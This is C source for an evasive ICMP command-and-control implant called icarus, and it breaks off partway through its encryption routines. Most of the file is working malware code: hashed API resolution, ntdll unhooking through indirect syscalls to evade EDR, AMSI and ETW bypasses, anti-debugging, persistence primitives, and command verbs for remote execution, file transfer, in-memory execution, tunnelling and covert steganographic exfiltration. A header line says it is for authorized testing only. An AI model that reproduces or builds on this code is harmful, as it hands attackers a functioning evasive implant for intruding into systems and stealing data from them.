/*
 * icarus.c — ICMP C2 implant
 *
 * Single-file build:
 *   gcc -Wall -Wextra -O2 -D_FORTIFY_SOURCE=2 -fPIE -fvisibility=hidden \
 *       -o icarus icarus.c -lcrypto -ldl -pie && strip -s icarus
 *
 * Deploy:  echo -n <key> | sudo ./icarus   (pipe key, no trace)
 *          sudo ./icarus                   (prompts for key, no echo)
 * Debug:   sudo ./icarus -d -k <key>       (foreground, stderr output)
 *
 * For authorized penetration testing only.
 */

/* ================================================================
 *  PLATFORM
 * ================================================================ */
#ifdef _WIN32
  #include <winsock2.h>
  #include <ws2tcpip.h>
  #include <windows.h>
  #include <winternl.h>
  #pragma comment(lib, "ws2_32.lib")
  typedef SOCKET icarus_sock_t;
  #define ICARUS_BAD_SOCK  INVALID_SOCKET
  #define icarus_closesock closesocket
  #define icarus_sleep(s)  Sleep((s)*1000)

  /* Forward declarations for functions defined later */
  static void secure_wipe(void *p, size_t n);

  /* --- Dynamic API resolution (nothing suspicious in IAT) --- */

  static DWORD _djb2(const char *s) {
      DWORD h = 5381;
      while (*s) h = ((h << 5) + h) + (unsigned char)*s++;
      return h;
  }

  /* Walk PE export table from base address (works on any mapped image) */
  static FARPROC _resolve_base(BYTE *base, DWORD hash) {
      IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)base;
      IMAGE_NT_HEADERS *nt  = (IMAGE_NT_HEADERS *)(base + dos->e_lfanew);
      DWORD exp_rva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
      if (!exp_rva) return NULL;
      IMAGE_EXPORT_DIRECTORY *exp = (IMAGE_EXPORT_DIRECTORY *)(base + exp_rva);
      DWORD *names = (DWORD *)(base + exp->AddressOfNames);
      WORD  *ords  = (WORD  *)(base + exp->AddressOfNameOrdinals);
      DWORD *funcs = (DWORD *)(base + exp->AddressOfFunctions);
      for (DWORD i = 0; i < exp->NumberOfNames; i++) {
          if (_djb2((char *)base + names[i]) == hash)
              return (FARPROC)(base + funcs[ords[i]]);
      }
      return NULL;
  }

  static FARPROC _resolve(const char *mod, DWORD hash) {
      HMODULE hm = GetModuleHandleA(mod);
      if (!hm) hm = LoadLibraryA(mod);
      if (!hm) return NULL;
      return _resolve_base((BYTE *)hm, hash);
  }

  /* Pre-computed djb2 hashes — no API names in binary */
  #define H_IsDebuggerPresent         0xE6A24847
  #define H_CheckRemoteDebuggerPres   0x06638C15
  #define H_GetModuleFileNameA        0x13B8A14D
  #define H_CopyFileA                 0xAC2253C1
  #define H_MoveFileExA               0xB96B81BA
  #define H_RegOpenKeyExA             0x074A975C
  #define H_RegSetValueExA            0x345872EA
  #define H_RegDeleteValueA           0xB9A29E54
  #define H_RegCloseKey               0x736B3702
  #define H_GetSystemInfo             0x8308EFF6
  #define H_GlobalMemoryStatusEx      0xE4B211F0
  #define H_ShowWindow                0xE321461E
  #define H_GetConsoleWindow          0xE1DB2410
  #define H_ReadConsoleA              0xEB798E95
  #define H_GetStdHandle              0xF178843C
  #define H_ExitProcess               0xB769339E
  #define H_NtQueryInformationProcess 0xD034FC62
  #define H_NtProtectVirtualMemory    0x082962C8

  typedef BOOL  (WINAPI *fn_IsDebuggerPresent)(void);
  typedef BOOL  (WINAPI *fn_CheckRemoteDebuggerPresent)(HANDLE, PBOOL);
  typedef DWORD (WINAPI *fn_GetModuleFileNameA)(HMODULE, LPSTR, DWORD);
  typedef BOOL  (WINAPI *fn_CopyFileA)(LPCSTR, LPCSTR, BOOL);
  typedef BOOL  (WINAPI *fn_MoveFileExA)(LPCSTR, LPCSTR, DWORD);
  typedef LONG  (WINAPI *fn_RegOpenKeyExA)(HKEY, LPCSTR, DWORD, REGSAM, PHKEY);
  typedef LONG  (WINAPI *fn_RegSetValueExA)(HKEY, LPCSTR, DWORD, DWORD, const BYTE*, DWORD);
  typedef LONG  (WINAPI *fn_RegDeleteValueA)(HKEY, LPCSTR);
  typedef LONG  (WINAPI *fn_RegCloseKey)(HKEY);
  typedef void  (WINAPI *fn_GetSystemInfo)(LPSYSTEM_INFO);
  typedef BOOL  (WINAPI *fn_GlobalMemoryStatusEx)(LPMEMORYSTATUSEX);
  typedef BOOL  (WINAPI *fn_ShowWindow)(HWND, int);
  typedef HWND  (WINAPI *fn_GetConsoleWindow)(void);
  typedef BOOL  (WINAPI *fn_ReadConsoleA)(HANDLE, LPVOID, DWORD, LPDWORD, LPVOID);
  typedef HANDLE(WINAPI *fn_GetStdHandle)(DWORD);
  typedef void  (WINAPI *fn_ExitProcess)(UINT);
  typedef LONG  (NTAPI  *fn_NtQueryInformationProcess)(HANDLE, ULONG, PVOID, ULONG, PULONG);
  typedef LONG  (NTAPI  *fn_NtProtectVirtualMemory)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);

  /* Resolved at startup, stored in .bss (no IAT entry) */
  static fn_IsDebuggerPresent         pIsDebuggerPresent;
  static fn_CheckRemoteDebuggerPresent pCheckRemoteDebuggerPresent;
  static fn_GetModuleFileNameA        pGetModuleFileNameA;
  static fn_CopyFileA                 pCopyFileA;
  static fn_MoveFileExA               pMoveFileExA;
  static fn_RegOpenKeyExA             pRegOpenKeyExA;
  static fn_RegSetValueExA            pRegSetValueExA;
  static fn_RegDeleteValueA           pRegDeleteValueA;
  static fn_RegCloseKey               pRegCloseKey;
  static fn_GetSystemInfo             pGetSystemInfo;
  static fn_GlobalMemoryStatusEx      pGlobalMemoryStatusEx;
  static fn_ShowWindow                pShowWindow;
  static fn_GetConsoleWindow          pGetConsoleWindow;
  static fn_ReadConsoleA              pReadConsoleA;
  static fn_GetStdHandle              pGetStdHandle;
  static fn_ExitProcess               pExitProcess;
  static fn_NtQueryInformationProcess pNtQueryInformationProcess;
  static fn_NtProtectVirtualMemory    pNtProtectVirtualMemory;

  #define RCAST(T, call) ((T)(void *)(call))

  /* --- Indirect syscalls — bypass EDR hooks without touching ntdll memory --- */

  static DWORD _extract_ssn(BYTE *stub) {
      /* Clean ntdll stub: 4C 8B D1 B8 <ssn32> ... 0F 05 C3 */
      if (stub[0] == 0x4C && stub[1] == 0x8B && stub[2] == 0xD1 && stub[3] == 0xB8)
          return *(DWORD *)(stub + 4);
      return (DWORD)-1;
  }

  static BYTE *_find_syscall_gadget(HMODULE mod) {
      IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)mod;
      IMAGE_NT_HEADERS *nt  = (IMAGE_NT_HEADERS *)((BYTE *)mod + dos->e_lfanew);
      IMAGE_SECTION_HEADER *sec = IMAGE_FIRST_SECTION(nt);
      for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
          if (sec[i].Name[0] == '.' && sec[i].Name[1] == 't') {
              BYTE *start = (BYTE *)mod + sec[i].VirtualAddress;
              DWORD size  = sec[i].Misc.VirtualSize;
              for (DWORD j = 0; j + 2 < size; j++) {
                  if (start[j] == 0x0F && start[j+1] == 0x05 && start[j+2] == 0xC3)
                      return start + j;
              }
          }
      }
      return NULL;
  }

  /* NtProtectVirtualMemory via indirect syscall — return address is in ntdll */
  static LONG _isyscall_protect(DWORD ssn, BYTE *gadget,
                                HANDLE proc, PVOID *base, PSIZE_T size,
                                ULONG prot, PULONG old_prot) {
      LONG status;
      register PSIZE_T _r8 __asm__("r8") = size;
      register ULONG   _r9 __asm__("r9") = prot;
      __asm__ __volatile__(
          "mov %%rcx, %%r10\n\t"
          "mov %[oldp], %%r11\n\t"
          "sub $0x38, %%rsp\n\t"
          "mov %%r11, 0x20(%%rsp)\n\t"
          "call *%[gad]\n\t"
          "add $0x38, %%rsp"
          : "=a"(status)
          : "a"((ULONG_PTR)ssn),
            "c"(proc), "d"(base),
            "r"(_r8), "r"(_r9),
            [oldp] "r"((ULONG_PTR)old_prot),
            [gad]  "r"(gadget)
          : "r10", "r11", "memory"
      );
      return status;
  }

  static DWORD  g_ssn_protect;
  static BYTE  *g_syscall_gadget;

  /* --- ntdll unhooking — remap clean .text via indirect syscall --- */

  static void _win_unhook_ntdll(void) {
      HMODULE hooked = GetModuleHandleA("ntdll.dll");
      if (!hooked) return;

      wchar_t syspath[MAX_PATH];
      GetSystemDirectoryW(syspath, MAX_PATH);
      wchar_t fullpath[MAX_PATH];
      wsprintfW(fullpath, L"%s\\ntdll.dll", syspath);

      HANDLE hFile = CreateFileW(fullpath, GENERIC_READ, FILE_SHARE_READ,
                                 NULL, OPEN_EXISTING, 0, NULL);
      if (hFile == INVALID_HANDLE_VALUE) return;
      HANDLE hMap = CreateFileMappingW(hFile, NULL, PAGE_READONLY | SEC_IMAGE, 0, 0, NULL);
      CloseHandle(hFile);
      if (!hMap) return;
      BYTE *clean = (BYTE *)MapViewOfFile(hMap, FILE_MAP_READ, 0, 0, 0);
      CloseHandle(hMap);
      if (!clean) return;

      /* Extract SSN from clean copy + find syscall gadget in loaded ntdll */
      FARPROC cleanFunc = _resolve_base(clean, H_NtProtectVirtualMemory);
      if (!cleanFunc) { UnmapViewOfFile(clean); return; }
      DWORD ssn = _extract_ssn((BYTE *)cleanFunc);
      BYTE *gadget = _find_syscall_gadget(hooked);

      if (ssn == (DWORD)-1 || !gadget) {
          /* Fallback: call clean copy directly if indirect syscall fails */
          fn_NtProtectVirtualMemory cleanPVM = RCAST(fn_NtProtectVirtualMemory, cleanFunc);
          IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)hooked;
          IMAGE_NT_HEADERS *nt  = (IMAGE_NT_HEADERS *)((BYTE *)hooked + dos->e_lfanew);
          IMAGE_SECTION_HEADER *sec = IMAGE_FIRST_SECTION(nt);
          for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
              if (sec[i].Name[0] == '.' && sec[i].Name[1] == 't' &&
                  sec[i].Name[2] == 'e' && sec[i].Name[3] == 'x' &&
                  sec[i].Name[4] == 't') {
                  BYTE *ht = (BYTE *)hooked + sec[i].VirtualAddress;
                  BYTE *ct = clean + sec[i].VirtualAddress;
                  DWORD ts = sec[i].Misc.VirtualSize;
                  PVOID ba = ht; SIZE_T rg = ts; ULONG op;
                  cleanPVM((HANDLE)-1, &ba, &rg, PAGE_EXECUTE_READWRITE, &op);
                  memcpy(ht, ct, ts);
                  cleanPVM((HANDLE)-1, &ba, &rg, op, &op);
                  break;
              }
          }
          UnmapViewOfFile(clean);
          return;
      }

      /* Save for later use (AMSI/ETW fallback patches) */
      g_ssn_protect = ssn;
      g_syscall_gadget = gadget;

      /* Unhook via indirect syscall — return address lands in ntdll .text */
      IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)hooked;
      IMAGE_NT_HEADERS *nt  = (IMAGE_NT_HEADERS *)((BYTE *)hooked + dos->e_lfanew);
      IMAGE_SECTION_HEADER *sec = IMAGE_FIRST_SECTION(nt);
      for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
          if (sec[i].Name[0] == '.' && sec[i].Name[1] == 't' &&
              sec[i].Name[2] == 'e' && sec[i].Name[3] == 'x' &&
              sec[i].Name[4] == 't') {
              BYTE *hooked_text = (BYTE *)hooked + sec[i].VirtualAddress;
              BYTE *clean_text  = clean + sec[i].VirtualAddress;
              DWORD text_size   = sec[i].Misc.VirtualSize;
              PVOID base_addr   = hooked_text;
              SIZE_T region     = text_size;
              ULONG old_prot;
              _isyscall_protect(ssn, gadget, (HANDLE)-1, &base_addr,
                                &region, PAGE_EXECUTE_READWRITE, &old_prot);
              memcpy(hooked_text, clean_text, text_size);
              _isyscall_protect(ssn, gadget, (HANDLE)-1, &base_addr,
                                &region, old_prot, &old_prot);
              break;
          }
      }
      UnmapViewOfFile(clean);
  }

  static void _win_resolve_apis(void) {
      /* Unhook ntdll FIRST — subsequent resolutions get clean function pointers */
      _win_unhook_ntdll();

      pIsDebuggerPresent      = RCAST(fn_IsDebuggerPresent,      _resolve("kernel32.dll", H_IsDebuggerPresent));
      pCheckRemoteDebuggerPresent = RCAST(fn_CheckRemoteDebuggerPresent, _resolve("kernel32.dll", H_CheckRemoteDebuggerPres));
      pGetModuleFileNameA     = RCAST(fn_GetModuleFileNameA,     _resolve("kernel32.dll", H_GetModuleFileNameA));
      pCopyFileA              = RCAST(fn_CopyFileA,              _resolve("kernel32.dll", H_CopyFileA));
      pMoveFileExA            = RCAST(fn_MoveFileExA,            _resolve("kernel32.dll", H_MoveFileExA));
      pRegOpenKeyExA          = RCAST(fn_RegOpenKeyExA,          _resolve("advapi32.dll", H_RegOpenKeyExA));
      pRegSetValueExA         = RCAST(fn_RegSetValueExA,         _resolve("advapi32.dll", H_RegSetValueExA));
      pRegDeleteValueA        = RCAST(fn_RegDeleteValueA,        _resolve("advapi32.dll", H_RegDeleteValueA));
      pRegCloseKey            = RCAST(fn_RegCloseKey,            _resolve("advapi32.dll", H_RegCloseKey));
      pGetSystemInfo          = RCAST(fn_GetSystemInfo,          _resolve("kernel32.dll", H_GetSystemInfo));
      pGlobalMemoryStatusEx   = RCAST(fn_GlobalMemoryStatusEx,   _resolve("kernel32.dll", H_GlobalMemoryStatusEx));
      pShowWindow             = RCAST(fn_ShowWindow,             _resolve("user32.dll",   H_ShowWindow));
      pGetConsoleWindow       = RCAST(fn_GetConsoleWindow,       _resolve("kernel32.dll", H_GetConsoleWindow));
      pReadConsoleA           = RCAST(fn_ReadConsoleA,           _resolve("kernel32.dll", H_ReadConsoleA));
      pGetStdHandle           = RCAST(fn_GetStdHandle,           _resolve("kernel32.dll", H_GetStdHandle));
      pExitProcess            = RCAST(fn_ExitProcess,            _resolve("kernel32.dll", H_ExitProcess));
      pNtQueryInformationProcess = RCAST(fn_NtQueryInformationProcess, _resolve("ntdll.dll", H_NtQueryInformationProcess));
      pNtProtectVirtualMemory = RCAST(fn_NtProtectVirtualMemory, _resolve("ntdll.dll", H_NtProtectVirtualMemory));
  }

  /* --- AMSI + ETW bypass — hardware breakpoints (patchless, no memory modification) --- */

  #define H_AmsiScanBuffer  0x29FCD18E
  #define H_EtwEventWrite   0x24A8D022

  /* Addresses monitored by our VEH — set by _win_install_hwbp */
  static volatile ULONG_PTR g_hwbp_amsi;
  static volatile ULONG_PTR g_hwbp_etw;

  /* VEH handler: when hardware breakpoint fires on AMSI/ETW, force clean return */
  static LONG CALLBACK _win_veh_handler(EXCEPTION_POINTERS *ep) {
      if (ep->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP)
          return EXCEPTION_CONTINUE_SEARCH;

      ULONG_PTR rip = (ULONG_PTR)ep->ContextRecord->Rip;

      if (g_hwbp_amsi && rip == g_hwbp_amsi) {
          /* AmsiScanBuffer: set return value S_OK (0) and skip to return */
          ep->ContextRecord->Rax = 0; /* S_OK */
          ep->ContextRecord->Rip = *(ULONG_PTR *)ep->ContextRecord->Rsp;
          ep->ContextRecord->Rsp += sizeof(ULONG_PTR);
          return EXCEPTION_CONTINUE_EXECUTION;
      }
      if (g_hwbp_etw && rip == g_hwbp_etw) {
          /* EtwEventWrite: set return value 0 (success) and skip to return */
          ep->ContextRecord->Rax = 0;
          ep->ContextRecord->Rip = *(ULONG_PTR *)ep->ContextRecord->Rsp;
          ep->ContextRecord->Rsp += sizeof(ULONG_PTR);
          return EXCEPTION_CONTINUE_EXECUTION;
      }
      return EXCEPTION_CONTINUE_SEARCH;
  }

  /* Set hardware breakpoint via thread context (DR0-DR3) — no memory writes */
  static int _win_set_hwbp(int idx, ULONG_PTR addr) {
      CONTEXT ctx;
      ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
      HANDLE th = GetCurrentThread();
      if (!GetThreadContext(th, &ctx)) return 0;

      /* DR0-DR3 for addresses, DR7 for enable bits */
      switch (idx) {
          case 0: ctx.Dr0 = addr; break;
          case 1: ctx.Dr1 = addr; break;
          case 2: ctx.Dr2 = addr; break;
          case 3: ctx.Dr3 = addr; break;
          default: return 0;
      }
      /* Enable local breakpoint: bits 0,2,4,6 for DR0-DR3 (execute, len=0) */
      ctx.Dr7 |= (1ULL << (idx * 2));
      ctx.Dr7 &= ~(0xFULL << (16 + idx * 4)); /* condition=execute(00), len=1byte(00) */

      ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
      return SetThreadContext(th, &ctx);
  }

  static void _win_install_hwbp(void) {
      /* Register VEH handler FIRST (highest priority) */
      AddVectoredExceptionHandler(1, _win_veh_handler);

      /* Set DR0 on AmsiScanBuffer */
      char m[] = { 'a'^0x41, 'm'^0x41, 's'^0x41, 'i'^0x41, '.'^0x41,
                   'd'^0x41, 'l'^0x41, 'l'^0x41, 0 };
      for (int i = 0; m[i]; i++) m[i] ^= 0x41;
      HMODULE hamsi = LoadLibraryA(m);
      if (hamsi) {
          FARPROC scan = _resolve_base((BYTE *)hamsi, H_AmsiScanBuffer);
          if (scan) {
              g_hwbp_amsi = (ULONG_PTR)scan;
              _win_set_hwbp(0, g_hwbp_amsi);
          }
      }
      secure_wipe(m, sizeof(m));

      /* Set DR1 on EtwEventWrite */
      FARPROC etw = _resolve("ntdll.dll", H_EtwEventWrite);
      if (etw) {
          g_hwbp_etw = (ULONG_PTR)etw;
          _win_set_hwbp(1, g_hwbp_etw);
      }
  }

  /* Fallback: mem-patch via indirect syscall (preferred) or unhooked ntdll */
  static void _win_vprot(PVOID *addr, PSIZE_T sz, ULONG prot, PULONG old) {
      if (g_syscall_gadget && g_ssn_protect != (DWORD)-1)
          _isyscall_protect(g_ssn_protect, g_syscall_gadget,
                            (HANDLE)-1, addr, sz, prot, old);
      else if (pNtProtectVirtualMemory)
          pNtProtectVirtualMemory((HANDLE)-1, addr, sz, prot, old);
  }

  static void _win_patch_amsi_fallback(void) {
      if (!pNtProtectVirtualMemory && !g_syscall_gadget) return;
      char m[] = { 'a'^0x41, 'm'^0x41, 's'^0x41, 'i'^0x41, '.'^0x41,
                   'd'^0x41, 'l'^0x41, 'l'^0x41, 0 };
      for (int i = 0; m[i]; i++) m[i] ^= 0x41;
      HMODULE hm = LoadLibraryA(m);
      if (!hm) return;
      FARPROC target = _resolve_base((BYTE *)hm, H_AmsiScanBuffer);
      if (!target) return;
      unsigned char p[] = { 0x31, 0xC0, 0xC3 };
      PVOID addr = target;
      SIZE_T sz = sizeof(p);
      ULONG old;
      _win_vprot(&addr, &sz, PAGE_EXECUTE_READWRITE, &old);
      memcpy(target, p, sizeof(p));
      _win_vprot(&addr, &sz, old, &old);
  }

  static void _win_patch_etw_fallback(void) {
      if (!pNtProtectVirtualMemory && !g_syscall_gadget) return;
      FARPROC target = _resolve("ntdll.dll", H_EtwEventWrite);
      if (!target) return;
      unsigned char p[] = { 0x31, 0xC0, 0xC3 };
      PVOID addr = target;
      SIZE_T sz = sizeof(p);
      ULONG old;
      _win_vprot(&addr, &sz, PAGE_EXECUTE_READWRITE, &old);
      memcpy(target, p, sizeof(p));
      _win_vprot(&addr, &sz, old, &old);
  }

  /* Sleep-time key encryption typedefs (implementation after globals) */
  typedef BOOL (WINAPI *fn_CryptProtectMemory)(LPVOID, DWORD, DWORD);
  typedef BOOL (WINAPI *fn_CryptUnprotectMemory)(LPVOID, DWORD, DWORD);
  #define H_CryptProtectMemory   0x51F0D791
  #define H_CryptUnprotectMemory 0xEE5E9DB4
  #define CRYPT_SAME_PROCESS     0

  /* Portable time shims for stego */
  static void _win_gettimeofday(long *sec, long *usec) {
      FILETIME ft;
      GetSystemTimeAsFileTime(&ft);
      ULARGE_INTEGER ul;
      ul.LowPart = ft.dwLowDateTime;
      ul.HighPart = ft.dwHighDateTime;
      ul.QuadPart -= 116444736000000000ULL;
      *sec  = (long)(ul.QuadPart / 10000000ULL);
      *usec = (long)((ul.QuadPart % 10000000ULL) / 10ULL);
  }
  static long _win_monotonic_ms(void) {
      return (long)GetTickCount64();
  }

  /* Winsock tunnel helpers */
  static icarus_sock_t _win_tcp_connect(const char *host, int port) {
      struct sockaddr_in sa;
      memset(&sa, 0, sizeof(sa));
      sa.sin_family = AF_INET;
      sa.sin_port = htons((uint16_t)port);
      if (inet_pton(AF_INET, host, &sa.sin_addr) != 1) return INVALID_SOCKET;
      SOCKET s = socket(AF_INET, SOCK_STREAM, 0);
      if (s == INVALID_SOCKET) return INVALID_SOCKET;
      u_long nb = 1;
      ioctlsocket(s, FIONBIO, &nb);
      connect(s, (struct sockaddr *)&sa, sizeof(sa));
      fd_set wfds;
      FD_ZERO(&wfds);
      FD_SET(s, &wfds);
      struct timeval tv = {5, 0};
      if (select(0, NULL, &wfds, NULL, &tv) <= 0)
          { closesocket(s); return INVALID_SOCKET; }
      int err = 0; int el = sizeof(err);
      getsockopt(s, SOL_SOCKET, SO_ERROR, (char *)&err, &el);
      if (err) { closesocket(s); return INVALID_SOCKET; }
      nb = 0;
      ioctlsocket(s, FIONBIO, &nb);
      return s;
  }
#else
  #include <unistd.h>
  #include <errno.h>
  #include <sys/types.h>
  #include <sys/socket.h>
  #include <sys/wait.h>
  #include <sys/stat.h>
  #include <sys/select.h>
  #include <netinet/in.h>
  #include <arpa/inet.h>
  #include <fcntl.h>
  #include <limits.h>
  #include <dirent.h>
  #include <dlfcn.h>
  #include <math.h>
  #include <termios.h>
  #ifdef __linux__
    #include <sys/prctl.h>
    #include <sys/ptrace.h>
    #include <sys/syscall.h>
  #elif defined(__APPLE__)
    #include <sys/ptrace.h>
    #include <sys/sysctl.h>
    #include <sys/xattr.h>
    #include <mach-o/dyld.h>
    #include <pthread.h>
    #ifndef PT_DENY_ATTACH
      #define PT_DENY_ATTACH 31
    #endif
  #endif
  #include <sys/mman.h>
  typedef int icarus_sock_t;
  #define ICARUS_BAD_SOCK  (-1)
  #define icarus_closesock close
  #define icarus_sleep(s)  sleep(s)
#endif

#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <stddef.h>
#include <string.h>
#include <signal.h>
#include <time.h>
#ifndef _WIN32
  #include <sys/time.h>
#endif

#include <openssl/evp.h>
#include <openssl/hmac.h>
#include <openssl/rand.h>
#include <zlib.h>

/* ================================================================
 *  PORTABLE IP / ICMP HEADERS
 * ================================================================ */
typedef struct {
    uint8_t  ver_ihl;
    uint8_t  tos;
    uint16_t tot_len;
    uint16_t id;
    uint16_t frag_off;
    uint8_t  ttl;
    uint8_t  protocol;
    uint16_t checksum;
    uint32_t saddr;
    uint32_t daddr;
} icarus_ip_t;

typedef struct {
    uint8_t  type;
    uint8_t  code;
    uint16_t checksum;
    uint16_t id;
    uint16_t seq;
} icarus_icmp_t;

#define ICARUS_IP_IHL(ip)  (((ip)->ver_ihl & 0x0F) * 4)
#define ICARUS_ICMP_LEN    8
#define ICMP_TYPE_ECHO     8
#define ICMP_TYPE_REPLY    0

/* ================================================================
 *  CONSTANTS
 * ================================================================ */
#define SALT_LEN        16
#define IV_LEN          12
#define TAG_LEN         16
#define CRYPTO_OVERHEAD (SALT_LEN + IV_LEN + TAG_LEN)
#define KDF_ITERATIONS  600000
#define BUFF_SIZE       1500
#define SECRET_MAX      64

/* Fast mode frame (Phase 2) */
#define FRAME_SIZE      12
#define FRAME_DATA_MAX  10

#define VERB_CMD_CHUNK  'E'
#define VERB_CMD_RUN    'R'
#define VERB_CMD_POLL   'P'
#define VERB_CMD_SLEEP  'S'
#define VERB_CMD_WAKE   'W'
#define VERB_CMD_DOWNLOAD 'D'
#define VERB_CMD_UPLOAD   'U'
#define VERB_CMD_UPLOAD_END 'X'
#define VERB_CMD_KILL     'K'
#define VERB_CMD_HELLO    'H'
#define VERB_CMD_ACTIVATE 'A'
#define VERB_CMD_MEMEXEC  'M'
#define VERB_CMD_TUNNEL   'T'
#define VERB_CMD_FORWARD  'F'
#define VERB_CMD_TCLOSE   'C'
#define VERB_CMD_RELAY    'Y'
#define VERB_CMD_UNRELAY  'Z'
#define VERB_CMD_NONCE    'N'

#define VERB_RPL_ACK    0x80
#define VERB_RPL_DATA   0x81
#define VERB_RPL_EOF    0x82
#define VERB_RPL_IDLE   0x83
#define VERB_RPL_ERR    0x84

/* Ghost mode stego (Phase 3) — LSB-2 with keystream */
#define STEGO_PAYLOAD_SIZE  56
#define STEGO_DATA_PER_PKT  8
#define STEGO_PAT_LEN       40
#define STEGO_LSB_POSITIONS 32  /* 32 positions × 2 bits = 64 bits = 8 bytes */
#define STEGO_USEC_OFF      8  /* Fixed wire offset: 8-byte sec + usec at byte 8 */
#define STEGO_ID_DATA_BYTES 2   /* extra bytes encoded in ICMP ID on output path */

#define STEGO_FT_DATA   0
#define STEGO_FT_EOF    1
#define STEGO_FT_CMD    2
#define STEGO_FT_STATUS 3

#define STEGO_BURST_MAX 8  /* max packets per timing tick when queue is deep */

/* Opaque predicates */
#define OP_TRUE(x)   (((x) * (x) + (x)) % 2 == 0)
#define OP_FALSE(x)  (((x) | 1) == 0)

/* ================================================================
 *  GLOBALS
 * ================================================================ */

static char         g_secret_key[SECRET_MAX];
static volatile int g_dormant;

#define CMDBUF_MAX  4096
#define OUTBUF_MAX  65536
static char          g_cmdbuf[CMDBUF_MAX];
static int           g_cmdlen;
static unsigned char g_outbuf[OUTBUF_MAX];
static int           g_outlen;
static int           g_outpos;

/* File transfer state */
static volatile int g_self_destruct;
static int  g_upload_mode;
static int  g_upload_size;
static char g_filepath[256];

/* Ghost mode state */
static uint16_t g_stego_id;
static uint32_t g_daedalus_addr;
static uint16_t g_stego_seq;
static int      g_stego_sending;

/* Jitter profiling — EMA of incoming stego inter-arrival times */
static long     g_last_stego_recv_ms;
static int      g_stego_lambda_ms = 1000;  /* adaptive Poisson mean */

/* TCP tunnel state — multiplexed channels */
#define TUNNEL_MAX_CH 8
static icarus_sock_t g_tunnel_fd[TUNNEL_MAX_CH];
static void _init_tunnel_fds(void) {
    for (int i = 0; i < TUNNEL_MAX_CH; i++) g_tunnel_fd[i] = ICARUS_BAD_SOCK;
}

/* Mesh relay state */
static uint32_t g_relay_target;
static uint16_t g_relay_id;

/* ECDH session state */
static unsigned char g_session_key[32];
static int           g_has_session;
static int           g_session_pending;
static uint32_t      g_key_epoch;

/* Handshake nonce — single-use, prevents replay of captured ECDH */
static unsigned char g_hs_nonce[8];
static int           g_hs_nonce_valid;

/* Lock sensitive key buffers to prevent swap exposure */
static void lock_key_pages(void) {
#ifndef _WIN32
    mlock(g_secret_key, sizeof(g_secret_key));
    mlock(g_session_key, sizeof(g_session_key));
#else
    VirtualLock(g_secret_key, sizeof(g_secret_key));
    VirtualLock(g_session_key, sizeof(g_session_key));
#endif
}

/* ================================================================
 *  UTILS
 * ================================================================ */

#define XK 0x5A
__attribute__((noinline))
static void xd(char *dst, const unsigned char *src, int len) {
    volatile const unsigned char *vs = src;
    for (int i = 0; i < len; i++) dst[i] = vs[i] ^ XK;
    dst[len] = '\0';
}

static void secure_wipe(void *p, size_t n) {
    volatile unsigned char *v = (volatile unsigned char *)p;
    while (n--) *v++ = 0;
}

static uint32_t djb2(const char *s) {
    uint32_t h = 5381;
    while (*s) h = h * 33 + (unsigned char)*s++;
    return h;
}

static uint16_t icmp_checksum(const void *data, int len) {
    const uint16_t *p = (const uint16_t *)data;
    uint32_t sum = 0;
    for (; len > 1; len -= 2) sum += *p++;
    if (len == 1) sum += *(const uint8_t *)p;
    sum = (sum >> 16) + (sum & 0xFFFF);
    sum += (sum >> 16);
    return (uint16_t)~sum;
}

/* ================================================================
 *  CRYPTO
 * ================================================================ */

#define KEY_ROTATION_INTERVAL 256

static void rotate_session_key(void) {
    unsigned char pre[36];
    memcpy(pre, g_session_key, 32);
    pre[32] = (unsigned char)(g_key_epoch >> 24);
    pre[33] = (unsigned char)(g_key_epoch >> 16);
    pre[34] = (unsigned char)(g_key_epoch >> 8);
    pre[35] = (unsigned char)(g_key_epoch);
    EVP_Digest(pre, 36, g_session_key, NULL, EVP_sha256(), NULL);
    secure_wipe(pre, sizeof(pre));
}

static int derive_key(const unsigned char *salt, unsigned char *key_out) {
    if (g_has_session) {
        memcpy(key_out, g_session_key, 32);
        return 1;
    }
    return PKCS5_PBKDF2_HMAC(g_secret_key, (int)strlen(g_secret_key),
                              salt, SALT_LEN,
                              KDF_ITERATIONS, EVP_sha256(),
                              32, key_out);
}

static int crypto_decrypt(const unsigned char *in, int in_len, unsigned char *out) {
    if (in_len < CRYPTO_OVERHEAD + 1) return -1;
    const unsigned char *salt = in;
    const unsigned char *iv   = in + SALT_LEN;
    int ct_len = in_len - CRYPTO_OVERHEAD;
    const unsigned char *ct   = in + SALT_LEN + IV_LEN;
    unsigned char tag[TAG_LEN];
    memcpy(tag, ct + ct_len, TAG_LEN);
    unsigned char key[32];
    if (derive_key(salt, key) != 1) return -1;
    EVP_CIPHER_CTX *ctx = EVP_CIPHER_CTX_new();
    if (!ctx) { secure_wipe(key, 32); return -1; }
    int len, pt_len = -1;
    if (EVP_DecryptInit_ex(ctx, EVP_aes_256_gcm(), NULL, NULL, NULL) != 1)   goto dec_done;
    if (EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_SET_IVLEN, IV_LEN, NULL) != 1) goto dec_done;
    if (EVP_DecryptInit_ex(ctx, NULL, NULL, key, iv) != 1)                    goto dec_done;
    if (EVP_DecryptUpdate(ctx, out, &len, ct, ct_len) != 1)                   goto dec_done;
    pt_len = len;
    if (EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_SET_TAG, TAG_LEN, tag) != 1)   goto dec_done;
    if (EVP_DecryptFinal_ex(ctx, out + pt_len, &len) != 1) { pt_len = -1; goto dec_done; }
    pt_len += len;
dec_done:
    EVP_CIPHER_CTX_free(ctx);
    secure_wipe(key, 32);
    return pt_len;
}

static int crypto_encrypt(const unsigned char *in, int in_len, unsigned char *out) {
    unsigned char salt[SALT_LEN], iv[IV_LEN];
    if (RAND_bytes(salt, SALT_LEN) != 1 || RAND_bytes(iv, IV_LEN) != 1) return -1;
    unsigned char key[32];
